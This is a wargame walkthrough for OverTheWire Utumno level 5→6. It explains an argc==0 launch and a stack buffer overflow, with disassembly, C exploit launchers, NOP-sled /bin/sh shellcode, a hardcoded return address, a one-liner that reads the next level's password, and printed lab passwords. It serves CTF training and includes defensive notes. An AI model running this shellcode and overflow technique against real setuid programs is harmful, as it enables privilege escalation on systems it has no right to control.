---
title: "OverTheWire Utumno — Level 5 → 6"
description: "A step by step tutorial for OverTheWire Utumno Level 5 → 6."
pubDate: "2025-01-20"
slug: "overTheWire-Utumno-Level-5-to-6"
category: "Reverse Engineering"
series: "utumno"
seriesOrder: 6
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "buffer-overflow", "shellcode", "gdb", "ssh"]
officialUrl: "https://overthewire.org/wargames/utumno/utumno6.html"
comments: true
readingTime: 4
---

## Login

Use the password from **Level 4 → 5**:

```bash
ssh utumno5@utumno.labs.overthewire.org -p 2227
# password: woucaejiek
```

Then move to the game folder:

```bash
cd /utumno
```

---

## Task

Binary: **`/utumno/utumno5`**

* The program only proceeds if **`argc == 0`** (like earlier levels); otherwise it prints a message then exits.
* When `argc==0`, it **prints one environment variable** (the 10th slot) via `printf("Here we go - %s\n", envp[9])` and then calls `hihi(envp[9])`.
* In `hihi`, it copies the string into a **12-byte local buffer**:

  * If `strlen(s) > 0x13` (19), it uses `strncpy(dst, s, 0x14)` (20 bytes) → overflow.
  * Otherwise it uses `strcpy(dst, s)` → overflow when `len > 12`.

**Goal:** Force `argc==0`, ensure enough environment variables, then overflow the stack via the printed env var to **control EIP** and **return into a NOP sled + shellcode** stored in another env var.

---

## Under the Hood: `argc == 0` and Broken Bounds Logic

Two classic C systems quirks combine in `utumno5`:

```text
  execve("/utumno/utumno5", NULL, envp)
       │
       ├── Linux kernel populates argv[] = { NULL } ──▶ argc == 0
       ├── main() indexes envp[9] directly without verifying envp length
       └── hihi(envp[9]):
             ├── local char dst[12]  (at ebp-0x0c)
             ├── if (strlen(s) > 19) strncpy(dst, s, 20)  ──▶ copies 20 B into 12 B!
             └── else                strcpy(dst, s)        ──▶ copies up to 19 B into 12 B!
```

* **How `argc == 0` works in POSIX:** Shells normally set `argv[0]` to the program name so `argc >= 1`, yet the raw `execve(path, argv, envp)` syscall allows passing an empty argument vector (`argv = { NULL }`), producing `argc == 0` inside `main()`.
* **Why the bounds check fails in both branches:** Even when `strlen(s) > 19`, `hihi()` passes `0x14` (20 bytes) to `strncpy()` for a 12-byte buffer—overflowing 4 bytes of saved `EBP` plus 4 bytes of saved `EIP` (12 + 4 + 4 = 20). And in the `<= 19` branch, `strcpy()` writes up to 20 bytes including the trailing NUL!
* **Defensive engineering note:** This exact `argc == 0` assumption caused the real-world **CVE-2021-4034 (PwnKit)** vulnerability in Polkit's `pkexec` (which read `argv[1]` out of bounds into `envp[0]` when `argc == 0`). Modern Linux kernels (5.18+) now mitigate empty `argv` in `execve`, and defensive C code always checks `if (argc < 1 || argv[0] == NULL)` and bounds copies strictly to `sizeof(dst) - 1` alongside `-fstack-protector-strong`, `NX`, and `PIE`.

---

## Source Code (Disassembly Excerpt)

`main` (relevant parts):

```asm
cmp  [ebp+0x8], 0x0          ; argc == 0 ?
je   ok_path
push msg                     ; else: puts + exit(1)
call puts
push 1
call exit

ok_path:
mov  eax, [ebp+0xc]          ; eax = envp
add  eax, 0x28               ; envp + 10*4 bytes
mov  eax, [eax]              ; eax = envp[9]
push eax
push fmt("Here we go - %s\n")
call printf
...
push eax                     ; hihi(envp[9])
call hihi
```

`hihi`:

```asm
sub  esp, 0xc                ; 12-byte local buffer
push [ebp+0x8]
call strlen
cmp  eax, 0x13               ; > 19 ?
jbe  short_use_strcpy
push 0x14                    ; 20 bytes (!)
push [ebp+0x8]
lea  eax, [ebp-0xc]          ; 12-byte dst
push eax
call strncpy                 ; overflow
jmp  done

short_use_strcpy:
push [ebp+0x8]
lea  eax, [ebp-0xc]
push eax
call strcpy                  ; overflow if len > 12

done:
leave
ret
```

---

## Exploitation Steps

### 1) Force `argc == 0`

A tiny launcher using `execve("/utumno/utumno5", NULL, envp)`:

```c
// code.c
#include <unistd.h>
int main(void){
    execve("/utumno/utumno5", NULL, NULL);
    return 0;
}
```

This **segfaults** because `printf` expects `envp[9]`. So give it enough env vars:

```c
#include <unistd.h>
int main(void){
    char *envp[] = {"A","B","C","D","E","F","G","H","I","J","K","L", NULL};
    execve("/utumno/utumno5", NULL, envp);
}
```

Now you’ll see:

```
Here we go - J
```

### 2) Prove the overflow using the printed env slot

Overflow the **10th env var** (index 9) to hit saved EIP:

```c
#include <unistd.h>
int main(void){
    char *envp[] = {"","","","","","","","","",
        "AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIII", NULL};
    execve("/utumno/utumno5", NULL, envp);
}
```

Running under a tracer shows:

```
... SIGSEGV si_addr=0x45454545  (# 'E')
```

So EIP lands on the `'E'`s—overflow confirmed.

### 3) Stage shellcode in a separate env var + pick a RET

Put a **NOP sled + `/bin//sh` shellcode** in **envp\[8]**, and use **envp\[9]** for the overflow + RET:

```c
#include <unistd.h>
int main(void){
    char *envp[] = {
        "","","","","","","","",
        /* envp[8]: sled + shellcode */
        "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
        "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
        "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
        "\x90\x90"
        "\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68"
        "\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80",
        /* envp[9]: overflow + RET (to sled) */
        "AAAABBBBCCCCDDDD\x8c\xdf\xff\xff",
        NULL
    };
    execve("/utumno/utumno5", NULL, envp);
}
```

Find an address **inside the sled** (example from gdb dump):

```
0xffffdf8c: 0x90909090 0x90909090 ...
```

So use **RET = `0xffffdf8c` → `\x8c\xdf\xff\xff`** appended after `...DDDD`.

### 4) Pop a shell & read the password

```bash
gcc -m32 code.c -o code
./code
$ whoami
utumno6
$ cat /etc/utumno_pass/utumno6
eiluquieth
```

---

## Password

From my run:

```
eiluquieth
```

---

## Quick One-liner

```bash
cat > /tmp/u5.c <<'EOF'
#include <unistd.h>
int main(void){
  char *envp[] = {
    "","","","","","","","",
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
    "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90"
    "\x90\x90"
    "\x31\xc9\xf7\xe1\xb0\x0b\x51\x68\x2f\x2f\x73\x68"
    "\x68\x2f\x62\x69\x6e\x89\xe3\xcd\x80",
    "AAAABBBBCCCCDDDD\x8c\xdf\xff\xff",
    NULL
  };
  execve("/utumno/utumno5", NULL, envp);
  return 0;
}
EOF
gcc -m32 /tmp/u5.c -o /tmp/u5 && /tmp/u5 && whoami && cat /etc/utumno_pass/utumno6
```

---

## Troubleshooting

* **Still exits immediately?** You didn’t force `argc==0`. Launch via `execve` with **`argv = NULL`**.
* **Segfault before printing?** Provide at least **10 env vars** so `printf("Here we go - %s", envp[9])` has a valid pointer.
* **RET not hit / wrong offset?** Keep the overflow in **envp\[9]** and verify with a marker (`EEEEs` → `0x45454545` in EIP).
* **Shellcode doesn’t run?**

  * Confirm the **RET points inside the sled** (dump stack with gdb and pick a stable address).
  * Add more NOPs for jitter tolerance; ensure **little-endian** RET bytes.
  * Avoid null bytes in the overflow string before RET.

---

**Congrats 🎉** You combined the **argc==0 trick** with an **env-driven stack overflow** to hijack control flow and jump into a sled + shellcode. Onward to **Level 6 → 7**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
